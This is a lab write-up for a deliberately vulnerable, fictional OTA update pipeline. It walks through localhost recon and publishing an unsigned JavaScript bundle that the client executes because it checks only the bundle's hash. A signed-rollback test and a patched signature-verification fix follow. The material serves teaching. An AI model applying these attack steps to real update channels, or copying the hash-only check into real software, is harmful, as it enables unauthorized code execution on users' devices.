# EXPLANATION — insecure-ota-updates

## Architecture overview

**Ridge Ledger** is a fictional trail-journal app delivered as an Over-The-Air (OTA) JavaScript pipeline. The "app binary" is a small Node/TypeScript OTA client at `:3000` that renders a phone-like device screen from the **currently applied** JS bundle. On launch it applies a factory bundle (version `10`) that ships inside the client, then checks a local **update origin** at `:3001` for a newer bundle and applies it. A bundle is not data — it is real JavaScript, and "applying" it means **executing** it inside the OTA runtime: a restricted `vm` sandbox whose only capability is an `apply()` function that redraws the screen (banner, journal entries, a runtime marker). This is an **Expo-like didactic pipeline** (`manifest → bundle → verify → execute`); it is not Expo, React Native, a store, or a real CDN, and it says nothing about any real vendor's OTA security.

The update origin publishes a `manifest` and the bundle bytes. The manifest carries `version`, an origin-relative `bundleUrl`, a `hash` (SHA-256 of the bundle bytes), an Ed25519 `signature`, and `createdAt`. The legitimate v11 release is served already signed; the historical v10 artifact stays hosted too. After `docker compose up`, opening `http://localhost:3000` already shows the v11 banner **Trail weather: fair** — OTA has already happened, so you can watch the mechanism work before attacking it.

The **trust boundary is the client**. The origin is untrusted infrastructure: even if it spoke TLS, TLS authenticates *the server you connected to*, not *the developer who wrote the bundle*. Only one principal is authorized to publish code — the holder of the developer **private key** — and the only place that fact can be checked is the client, using the developer **public key** pinned inside it (`app/src/config.ts`). That private key lives only on the author's machine and is never part of this lab. One more thing this lab **simulates rather than teaches**: the update origin also exposes **misconfigured staging publish routes** (`POST /publish`, `PUT /bundles/...`) without authentication — standing in for stolen deploy credentials or an internal publish API left open after compromise. That access is a **precondition**, not the client bug, and it is **not** what the fix changes. The attacker reaches the origin only over HTTP; they never edit files in this git repository.

Three properties stay distinct throughout — do not collapse them: **hash = integrity of bytes** (the file matches a digest), **signature = authenticity of the publisher** (the developer key attested that digest and version), **monotonic version = freshness** (it is newer than what we already trust). See `diagram.mmd`.

## The attack

Integrity answers *are these the bytes the digest names?* Authenticity answers *did the developer authorize these bytes?* The vulnerable client does the first and skips the second.

What follows is the attack from an **attacker's point of view**. You do **not** have this repository, `docker-compose.yml`, or `app/src/*.ts`. You only have what you can observe on the network and on services you can reach — the same tools you'd use against a real OTA client you don't control: a browser, `curl`, port probing, and reading JSON responses. The lab grants the ability to publish to the update origin (`POST /publish`) as an **explicit precondition** so you can focus on the client — not so you can discover how to compromise a deployment pipeline. Commands assume the vulnerable stack is running and you can reach `localhost`. On Windows PowerShell, if `curl` is an alias for `Invoke-WebRequest`, use `curl.exe`.

After the exploit works, reading the lab source confirms the mechanism; that confirmation step is at the end, not at the start.

### Phase 1 — What you can see without any server map

Open **http://localhost:3000**. You get a phone-like Ridge Ledger screen: banner **Trail weather: fair**, a trail journal, a **Check for updates** button, footer **Ridge Ledger · update 11**. You never installed anything from this page except HTML. The UI already changed since "install" — something pulled an update from elsewhere.

Open DevTools → **Network**, click **Check for updates**. You see exactly one interesting request from the browser:

```http
POST /device/check-update HTTP/1.1
Host: localhost:3000
```

The response is JSON — the device's view of itself:

```json
{
  "runtimeVersion": "1",
  "embeddedVersion": 10,
  "appliedVersion": 11,
  "appliedHash": "6c81dacd4604e88d85352dbf2e343391d3b710d10241ac1bc7eb9f58ec4db9e1",
  "runtimeMarker": "ridge-ledger-v11",
  "banner": "Trail weather: fair",
  "lastRejectReason": null
}
```

`embeddedVersion: 10` vs `appliedVersion: 11` tells you the client shipped with one release and **applied a newer one over the air**. `appliedHash` means it verified downloaded **bytes** against a digest — not just parsed JSON. That update did **not** go through the browser: there is no request to `:3001` (or any other host) in the Network tab. The device server fetches updates itself. So your recon must find that backend, not assume it lives on `:3000`.

View page source on the device screen and you also learn `POST /device/check-update` without reading any route file — it is inline in the HTML. `GET /device/state` is not linked in the UI, but it is a natural probe once you know the `/device/` prefix from the POST:

```bash
curl.exe http://localhost:3000/device/state
```

Same JSON as after **Check for updates**, without triggering a new fetch.

### Phase 2 — Find the update origin (no source code)

You know updates exist; you don't know the host or port. Real attackers get this from mobile traffic capture, reverse-engineering the app binary, DNS names in a config, or scanning the network around the app.

On this lab host, the origin is published next to the device. Probe the ports around the app:

```bash
curl.exe -s -o NUL -w "%{http_code}" http://localhost:3000/
curl.exe -s -o NUL -w "%{http_code}" http://localhost:3001/
```

`:3000` returns `200` (the phone). `:3001` returns something other than connection refused — another HTTP service. That is your update origin candidate. (A port scanner would show the same pair; you are not reading Compose files to learn it.)

Nothing on `:3001`'s root tells you the API. **Enumerate** — the same way you'd probe an unknown CDN:

```bash
curl.exe -i http://localhost:3001/manifest
curl.exe -i http://localhost:3001/releases
curl.exe -i http://localhost:3001/updates
```

`/manifest` returns `200` and JSON. `/releases` returns a version list. `/updates` (and other guesses) `404`. You discovered the origin's surface by **probing**, not by reading `origin/src/index.ts`.

```bash
curl.exe http://localhost:3001/manifest
```

```json
{
  "runtimeVersion": "1",
  "version": 11,
  "bundleUrl": "/bundles/11.js",
  "hash": "6c81dacd4604e88d85352dbf2e343391d3b710d10241ac1bc7eb9f58ec4db9e1",
  "signature": "tPb9qcl5BISkaRSnbdk5lcZZUzQ+9o+Gyem7zC09BGra9ZxLbhtw59o+omJ5ACO9rGzAr43HV8MjYdJUguo1Ag==",
  "createdAt": "2026-01-15T00:00:00.000Z"
}
```

The manifest names a **bundle URL**, a **hash**, and a **signature**. Follow the pointer the server gave you — no need to guess `/bundles/`:

```bash
curl.exe http://localhost:3001/bundles/11.js
```

That body is JavaScript, not configuration — a call to `apply({ banner: 'Trail weather: fair', runtimeMarker: 'ridge-ledger-v11', ... })`. The banner on the phone matches the bundle. **Applying an OTA update means executing this file inside the client's runtime**, not displaying it as text.

`GET /releases` lists other hosted versions (including v10). You will use that later for rollback; you found it by enumeration, not because a README told you.

Probe write methods so the lab can stand in for a compromised delivery path without you having to steal real credentials first:

```bash
curl.exe -i -X POST http://localhost:3001/publish -H "Content-Type: application/json" -d "{}"
curl.exe -i -X PUT http://localhost:3001/bundles/11.js -H "Content-Type: application/javascript" --data "probe"
```

`POST /publish` answers **`400`** with `"bundle required"` / `"signature required"` — the route exists. `PUT /bundles/11.js` answers **`204`** and overwrites hosted bundle bytes without touching the manifest.

The write endpoint is **deliberately a simulation of an attacker-controlled update origin**, not the vulnerability being taught. In a real deployment, this position could come from stolen CI credentials, compromised deployment infrastructure, an exposed object-storage write key, or an internal publishing API reachable after another compromise. The lab exposes `POST /publish` without authentication **solely to remove that unrelated prerequisite from the exercise**. Do not read "can publish" as the finding. **The finding begins after the attacker can publish:** the client accepts attacker-authored executable code because it verifies integrity without verifying publisher authenticity.

### Phase 3 — Black-box: what does the client actually check?

At this point, the attacker **already controls what the update origin serves**. That is an **explicit lab precondition**. The question is no longer "can the attacker publish?" but **"what does the client do when the attacker publishes?"**

You still do not know whether the client verifies the **signature**, the **hash**, both, or neither. Infer it by changing what the origin serves and watching the device — over HTTP only, the way you would against a closed-source app once you control the update host.

```
Attacker obtains write capability
          │
          ▼
Can replace/publish OTA artifact
          │
          ▼
        CLIENT
          │
          ├── hash matches? ── YES
          │
          ├── signature valid? ── NOT CHECKED
          │
          ▼
      EXECUTE CODE
```

First experiment — **overwrite the bundle bytes, leave the manifest alone**. You discovered `PUT /bundles/11.js` in Phase 2. Replace the file with garbage while `/manifest` still advertises the old hash:

```bash
curl.exe -X PUT http://localhost:3001/bundles/11.js -H "Content-Type: application/javascript" --data "not-a-real-bundle"
curl.exe -X POST http://localhost:3000/device/check-update
```

The phone stays on **Trail weather: fair**. The JSON reports `"lastRejectReason": "hash-mismatch"`. **Conclusion:** the client recomputes SHA-256 over downloaded bytes and compares them to `manifest.hash`. **Hash = integrity of bytes.**

Restore the legitimate release before the main attack (`POST /releases/current` with `{"version":11}` — another route you discover by probing `POST` on paths near `/releases`):

```bash
curl.exe -X POST http://localhost:3001/releases/current -H "Content-Type: application/json" -d "{\"version\":11}"
```

Second experiment — **publish a new release through the staging API** with a matching hash but a **garbage signature**. No private key, no repo files — only HTTP:

```bash
curl.exe -X POST http://localhost:3001/publish ^
  -H "Content-Type: application/json" ^
  -d "{\"version\":99,\"signature\":\"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==\",\"bundle\":\"apply({ version: 99, banner: 'OTA UPDATE COMPROMISED', runtimeMarker: 'OTA UPDATE COMPROMISED', entries: [{ trail: 'attacker-controlled', note: 'Shipped through OTA without a developer signature.' }] });\\n\"}"
```

(PowerShell users: build the JSON in a here-string or use `python -c` with `requests.post` — the point is **`POST /publish` on `:3001`**, not writing under `origin/releases/` in the repo.)

Confirm the origin now advertises your release:

```bash
curl.exe http://localhost:3001/manifest
curl.exe http://localhost:3001/bundles/99.js
```

Trigger one update cycle:

```bash
curl.exe -X POST http://localhost:3000/device/check-update
```

On the **vulnerable** client the integrity check passes (hash matches **your** bytes) and the **signature is never validated**. The OTA runtime **executes** your JavaScript.

Proof is on the **device**, not in a manifest you typed by hand on disk:

- Reload **http://localhost:3000** — banner **OTA UPDATE COMPROMISED** (large, red).
- `curl.exe http://localhost:3000/device/state`:

```json
{
  "runtimeVersion": "1",
  "embeddedVersion": 10,
  "appliedVersion": 99,
  "appliedHash": "<sha256 of the bundle you published>",
  "runtimeMarker": "OTA UPDATE COMPROMISED",
  "banner": "OTA UPDATE COMPROMISED",
  "lastRejectReason": null
}
```

`runtimeMarker` is not copied from the manifest; it exists only because the sandbox **ran** your `apply()`. **Conclusion:** matching an **untrusted** hash is treated as enough to execute. **Signature = authenticity of the publisher** — and the vulnerable client never enforced it.

This is **code execution within the OTA runtime**, not editing lab seed files on disk.

`exploit/run.py` automates the same HTTP publish path for verification; it is not a different attack.

### Phase 4 — Same attack, patched client

Repeat Phase 3 on the patched stack (same `POST /publish`, same garbage signature, same device POST). The device stays on v11; `"lastRejectReason": "invalid-signature"`. **Authenticity** is enforced before the hash is trusted.

### Phase 5 — Rollback (freshness, still from the attacker's seat)

You already enumerated `/releases` and saw v10 still hosted. On the patched stack, with the device on v11, re-point the origin at the **legitimate signed v10** over HTTP — do not alter the v10 artifacts:

```bash
curl.exe -X POST http://localhost:3001/releases/current -H "Content-Type: application/json" -d "{\"version\":10}"
curl.exe -X POST http://localhost:3000/device/check-update
```

Signature verifies. Hash matches. The client still refuses: `"lastRejectReason": "rollback"`. **Monotonic version = freshness**. (`python exploit/run.py --rollback` runs this sequence.)

### What the source code adds (after the fact)

If you open this repo **after** the black-box exploit, the behavior you inferred maps cleanly: `app/src/ota/check.ts` shows the client calls `GET /manifest` then `GET bundleUrl`; `app/src/ota/apply.ts` shows hash equality authorizing execute while `signature` is ignored; `patched/src/ota/apply.ts` adds verify-then-hash-then-`version > applied`. The walkthrough above is the path an attacker walks **without** that map — discovery, hypothesis, experiment, proof on the device.

## Impact

Given the simulated origin-write precondition, an attacker's JavaScript bundle is applied as the app UI — **code execution within the OTA runtime** — on every client that checks for updates, with no need to forge a signature, break TLS, or compromise a store. In this lab the proof is a hijacked banner; in a real product of this class the impact is whatever the bundle can do *inside that runtime*: rewriting the interface a user trusts, harvesting what the user types into it, phishing, or silently swapping application behavior across the whole install base at once. Because the substitution rides the normal update channel, it reaches users through the same mechanism they rely on for legitimate fixes. This is not "an integrity issue" in the abstract, and it is not sandbox or container escape — it is the app running code the developer never authorized.

## Why an AI-assisted implementation can produce this

Ask an assistant to "add OTA updates so we can ship JS changes without an app-store release," and every step the happy path needs is exactly the code it will write: a manifest with `version`, `bundleUrl`, and `hash`; a download; a `SHA-256` comparison so a truncated transfer fails loudly (integrity of bytes); a version check so the same release isn't re-applied every launch; a sandbox `apply()` that redraws the UI. Omit any of those and "Check for updates" is visibly broken. The one decision you can leave out **without breaking the demo** is authenticity of the publisher — pin a developer public key and refuse to execute unless the `signature` verifies over the version and digest. Because the origin serves a `hash` that matches whatever bytes it hosts, the hash check stays green regardless of who wrote those bytes, so nothing on the happy path reveals the gap.

The concrete shortcut to anchor is in `app/src/ota/apply.ts`: the line `if (hash !== manifest.hash)` treats *matching an untrusted digest* as sufficient authorization to execute. The digest is real and the comparison is correct — this is not a caricature like `if (signature === "valid")` or `if (false)`; a developer would ship it believing the update was protected. What's missing is the prior question: *was this digest attested by the developer key?* The fix reintroduces exactly that decision — verify the Ed25519 signature with the embedded public key **before** trusting the hash — and then adds the freshness check so a validly signed but stale artifact can't be replayed. This is application logic, not a type error: the compiler knows `manifest.hash` is a string; it cannot know that a string from an untrusted origin must not be the basis for executing code.

## The fix

The fix lives entirely in the client apply path (`patched/src/ota/apply.ts` overlays `app/src/ota/apply.ts`). The origin, manifests, legitimate signatures, sandbox, and OTA feature are unchanged. Where the vulnerable path trusts the hash directly, the patched path verifies the publisher first, then trusts the *signed* hash, then requires the version to be newer:

```
download
   │
   ▼
verify signature ── NO ──> reject
   │
  YES
   │
   ▼
verify hash ────── NO ──> reject
   │
  YES
   │
   ▼
verify version ─── NO ──> reject
   │
  YES
   │
   ▼
execute
```

```diff
+import crypto from 'crypto';
+import { DEVELOPER_PUBLIC_KEY_PEM, RUNTIME_VERSION } from '../config';
 // ...
-  const hash = sha256Hex(bundleBytes);
-
-  // Integrity of bytes: the file must match the digest the manifest advertises.
-  if (hash !== manifest.hash) {
+  // 1. Authenticity of the publisher. Verify the Ed25519 signature over the
+  //    canonical payload using the pinned developer public key. A missing or
+  //    garbage signature fails closed.
+  const payload = `v2:${RUNTIME_VERSION}:${manifest.version}:${manifest.hash}`;
+  let signatureValid = false;
+  try {
+    signatureValid = crypto.verify(
+      null,
+      Buffer.from(payload, 'utf8'),
+      crypto.createPublicKey(DEVELOPER_PUBLIC_KEY_PEM),
+      Buffer.from(manifest.signature ?? '', 'base64')
+    );
+  } catch {
+    signatureValid = false;
+  }
+  if (!signatureValid) {
+    state.setRejectReason('invalid-signature');
+    return;
+  }
+
+  // 2. Integrity of bytes — now against a TRUSTED digest, because step 1 proved
+  //    the developer signed exactly this hash.
+  const hash = sha256Hex(bundleBytes);
+  if (hash !== manifest.hash) {
     state.setRejectReason('hash-mismatch');
     return;
   }

-  // Skip re-applying the version we are already running.
-  if (manifest.version === state.getAppliedVersion()) {
+  // 3. Freshness. A valid signature on an OLD artifact is still not a current
+  //    update: execute only if the signed version is strictly newer.
+  if (manifest.version <= state.getAppliedVersion()) {
+    state.setRejectReason('rollback');
     return;
   }
```

The failure point was a single decision: executing based on an untrusted digest — integrity of bytes without authenticity of the publisher. Verifying the signature against the **embedded** public key restores the missing publisher check; comparing the hash *after* that makes the digest trustworthy; the strict `>` version check closes replay of an old signed release. The change is more than five lines because an Ed25519 verify plus a version comparison cannot be an honest one-liner — but it is still one function, no refactor. Hardening the origin (auth, TLS) is deliberately **out of scope**: origin write is a simulated precondition, and locking it down would hide the client bug that is the lesson.

## Hardened code

```typescript
export function applyDownloadedUpdate(manifest: Manifest, bundleBytes: Buffer): void {
  // 1. Authenticity of the publisher.
  const payload = `v2:${RUNTIME_VERSION}:${manifest.version}:${manifest.hash}`;
  let signatureValid = false;
  try {
    signatureValid = crypto.verify(
      null,
      Buffer.from(payload, 'utf8'),
      crypto.createPublicKey(DEVELOPER_PUBLIC_KEY_PEM),
      Buffer.from(manifest.signature ?? '', 'base64')
    );
  } catch {
    signatureValid = false;
  }
  if (!signatureValid) {
    state.setRejectReason('invalid-signature');
    return;
  }

  // 2. Integrity of bytes — against the now-trusted signed digest.
  const hash = sha256Hex(bundleBytes);
  if (hash !== manifest.hash) {
    state.setRejectReason('hash-mismatch');
    return;
  }

  // 3. Freshness — reject a validly signed but stale release.
  if (manifest.version <= state.getAppliedVersion()) {
    state.setRejectReason('rollback');
    return;
  }

  // Execute inside the OTA runtime and record it as current.
  const ui = executeBundle(bundleBytes.toString('utf8'));
  state.setUi(ui);
  state.commitApplied(manifest.version, hash);
}
```
